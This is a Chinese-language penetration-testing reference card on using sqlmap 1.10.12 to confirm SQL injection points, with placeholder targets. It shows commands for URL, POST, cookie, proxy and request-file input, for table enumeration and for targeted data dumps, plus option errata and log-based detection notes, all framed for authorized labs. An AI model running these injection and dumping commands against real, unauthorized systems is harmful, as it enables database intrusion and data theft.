# sqlmap 请求定制与注入点确认（R-WEB-26，含 R-KALI-045 补写）

- 服务：HTTP/Web 应用 ｜ 端口：`<PORT>` ｜ 动作：定制 URL 或原始请求并确认 SQL 注入点 ｜ 工具：`sqlmap` ｜ 适用系统与版本：sqlmap 1.10.12（Kali 包 1.10.12-1，源码选项表核对） ｜ 前提：获得授权；目标存在可控参数并已保存基线响应；`-r`/`-l` 导入的请求与日志必须属于授权目标 ｜ 占位符：`<TARGET_IP>`、`<PORT>`、`<REQ_FILE>`、`<PARAM>`、`<TABLE>`、`<OUTPUT_DIR>`、`<URL>`、`<VALUE>`、`<COOKIE>`、`<BURP_LOG>`、`<COLUMN>` ｜ 证据状态：靶场实测（既有卡）/文档核对（R-KALI-045 补写；原 R-WEB-26 段落保留原靶场实测）

## 直接 URL、请求头与并发控制

`sqlmap -u "http://<TARGET_IP>:<PORT>/sqli?id=1" --batch --headers="X-Lab: 1" --random-agent --level=2 --risk=1 --threads=2 --delay=0 --flush-session --dbs --output-dir=<OUTPUT_DIR>`
条件：需要从单个 GET 参数开始探测，并附带自定义请求头、随机 User-Agent、限速和线程控制时使用。
作用：`-u` 指定入口，`--headers` 附加业务或实验头，`--random-agent` 随机化 UA，`--level`/`--risk` 控制测试范围和风险，`--threads`/`--delay` 控制并发与间隔，`--flush-session` 清空旧会话后重新确认注入点。
`sqlmap -u "http://<TARGET_IP>:<PORT>/sqli?id=1" --batch --technique=U --level=1 --risk=1 --tables`
条件：已确认存在可用的 UNION 注入，并希望枚举表名时使用。
作用：`--technique=U` 只使用 UNION 查询，`--tables` 列出后端表；SQLite 后端不支持像 MySQL 那样枚举数据库列表，应改用表枚举或直接查询。

## 原始请求文件与参数指定

`sqlmap -r <REQ_FILE> -p <PARAM> --batch --level=2 --risk=1 --technique=BU --threads=2 --random-agent --dbs`
条件：请求包含特殊头、Cookie、POST body 或需要固定原始路径与方法时使用；`<REQ_FILE>` 为包含请求行、Host 头和空行的原始 HTTP 请求文件。
作用：`-r` 从文件读取完整请求，`-p` 明确注入参数，`--technique=BU` 同时尝试布尔盲注与 UNION，避免只依赖 URL 拼接时丢失上下文。
`sqlmap -u "http://<TARGET_IP>:<PORT>/sqli?id=1" --batch --technique=U --level=1 --risk=1 --dump -T <TABLE>`
条件：表名已确认，且需要对授权靶场的指定表做最小化导出时使用。
作用：`--dump -T <TABLE>` 只提取目标表数据，避免无范围地倾倒整个数据库；导出文件写入本地输出目录并保留请求日志。

## 预期输出与失败分支

- 命中时输出 `sqlmap identified the following injection point(s)`，下接 `Parameter: id (GET)`、`Type: UNION query`、`Title: Generic UNION query (NULL) - 1 column` 等字段；`--tables` 可看到表清单，`--dump -T` 可看到列值。
- 后端为 SQLite 时，`--dbs` 会提示 `on SQLite it is not possible to enumerate databases (use only '--tables')`；这不是“没有注入”，应改跑 `--tables` 或指定表查询。
- 未命中时通常没有 injection point 输出，仍可能以 0 退出；不要把退出码当作唯一判据，应检查 `sqlmap identified`、请求日志和响应差异。`--batch` 会采用默认选择，测试目标需要先确认不会触发破坏性查询。
- `--headers` 的冒号分隔值必须整体加引号；`-r` 请求文件要保留 CRLF/LF 和末尾空行，否则可能出现参数丢失或请求行解析错误。

## 对应检测观测

- Web 访问日志会看到同一参数的高频探测请求、`UNION`/布尔/错误载荷、随机 User-Agent 与 `--headers` 指定的头；`--threads` 会改变并发峰值。
- WAF 或反向代理可能记录 `sqlmap` 默认 UA、编码后的单引号、注释符和重复请求；使用 `--random-agent` 不会隐藏请求模式本身。
- 数据库审计或错误日志可能出现 SQL 语法错误、联合查询字段数不匹配和表名探测；`--flush-session` 只清理本地会话，不清除目标日志。

## POST/Cookie/代理与日志导入（R-KALI-045 补写）

`sqlmap -u <URL> --data '<PARAM>=<VALUE>' --cookie '<COOKIE>' --dbms=mysql --batch`
条件：POST 表单参数已知、需要携带会话 Cookie 并强制后端类型时使用。
作用：`--data` 以 `参数=值` 形式发 POST，`--cookie` 提供会话，`--dbms=mysql` 跳过指纹探测直接按 MySQL 语法测试，`--batch` 全程不询问。
`sqlmap -r <REQ_FILE> --dbms=mysql --batch`
条件：请求含特殊头、JSON body 或固定方法，已在代理中保存为原始请求文件时使用。
作用：`-r` 读取请求行、Host、头与 body 的完整上下文；与 `-u` 互斥，同时给会报 `option '-r' is incompatible with option '-u'`，请求体已在文件里，不要再给 `--data`。
`sqlmap -u <URL> --data '<PARAM>=<VALUE>' --proxy http://127.0.0.1:8080 --batch`
条件：需要通过本地 HTTP/SOCKS 代理转发或观察探测请求时使用。
作用：`--proxy` 接受 `http://`、`socks5://` 等代理地址，代理认证用 `--proxy-cred`；与 `-d` 直连数据库互斥。
`sqlmap -l <BURP_LOG> --batch`
条件：已有 Burp/WebScarab/HAR 代理日志，需要一次导入多个目标时使用。
作用：`-l` 从代理日志解析出目标列表再逐个测试，适合批量但要求日志内所有主机都在授权范围内；`-r` 只处理单个原始请求。
`sqlmap -r <REQ_FILE> --pivot-column <COLUMN> --dump -T <TABLE> --batch`
条件：大表导出需要按枢轴列分页、避免重复读取时使用。
作用：`--pivot-column` 指定枢轴列，配合 `--where`、`--start`、`--stop` 控制导出范围；`--pivot` 这个旧写法在 1.10.12 中不存在。

## 参数核对与勘误（R-KALI-045）

- `--burp` 在 1.10.12 已不存在：旧文档把它当「Burp 保存的请求文件」，现在读原始请求用 `-r <REQ_FILE>`，读 Burp/WebScarab/HAR 日志用 `-l <BURP_LOG>`；任务候选里的 `--burp <REQ_FILE>` 已按此改正。
- `--pivot` 不存在，只有 `--pivot-column`（表导出枢轴列）与 `--where`；把候选里的「枢纽请求」当成切换目标链是误解，1.10.12 没有该开关。
- `--data` 与 `-r` 二选一：`-r` 已带 body，再给 `--data` 会覆盖或冲突；`-u` 与 `-r` 同给直接报互斥错误。
- Cookie 有两种入口：`--cookie` 直接给值；经 `--header "Cookie: ..."` 传入时，源码会把该头按 `--cookie` 处理（其参数同样进入可测试集合），排查「为什么 Cookie 参数被测试」时看这里。
- `--dbms` 强制后端：常用别名有 `mysql`、`mssql`/`mssqlserver`、`postgresql`/`postgres`/`pgsql`、`oracle` 等（`lib/core/settings.py` 的别名表）；强制错类型会让 payload 语法不匹配，出现漏报或误报。
- `--batch` 从不询问、全部用默认选择；高级开关用 `-hh` 查看；`-v` 取 0–6；`--flush-session` 只清本地会话，不清目标日志。
- ghauri：本环境 Kali 源（main/non-free）与所用 PyPI 镜像都取不到该包，未取得官方 `--help`，因此不写未核对参数；需要时先按其上游文档核对。

## 补写失败分支与检测观测（R-KALI-045）

- `-r` 文件缺末尾空行、请求行或 Host 头：报请求文件解析错误或参数丢失；用 `cat -A <REQ_FILE>` 确认 CRLF 与结尾空行。
- `-r` 与 `-u` 同时给：直接报 `option '-r' is incompatible with option '-u' ('--url')` 并退出；只保留一个入口。
- `--dbms=mysql` 强制错后端：跳过指纹阶段后按错误语法发载荷，可能全量漏报或出现异常报错；不确定时先不加 `--dbms` 让 sqlmap 自行识别。
- `--pivot-column` 指定的列不存在或不是唯一键：导出分页错乱、重复或空结果；先用 `--columns` 确认列名。
- `-l` 日志含未授权主机：会一并测试；导入前先解析日志、筛出授权目标，或改用 `-r` 逐个确认。
- 检测观测：POST 参数高频重复、Cookie 固定复用、随机 UA、代理出口 IP；`-l` 会在短时间窗内对多主机发起相似探测，日志关联比单目标更明显；数据库侧可见语法错误、UNION 字段数不匹配与表名枚举。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地授权隔离靶场用 sqlmap 1.10.10#stable 实测，参数按 `sqlmap -hh` 与本地运行结果核对；sqlmap 为 GPLv2 许可（以项目仓库为准）。
- 补写来源（R-KALI-045）：Kali `sqlmap` `1.10.12-1`（`pool/main/s/sqlmap/sqlmap_1.10.12-1_all.deb`，SHA-256 `7583475fac3e4aa4cd57b908287a7ae32a7e61cee8597e0eb167d07f7623dc2b`）；核对包内 `lib/parse/cmdline.py`（`--data`、`--cookie`、`--proxy`、`--dbms`、`--batch`、`-r`、`-l`、`--pivot-column`）、`lib/core/option.py` 的互斥校验与 `lib/core/settings.py` 的 DBMS 别名；取得 2026-12-30 UTC；仅静态核对，未运行 sqlmap、未向任何目标发包；sqlmap 为 GPL-2.0，项目补写部分采用 MIT。
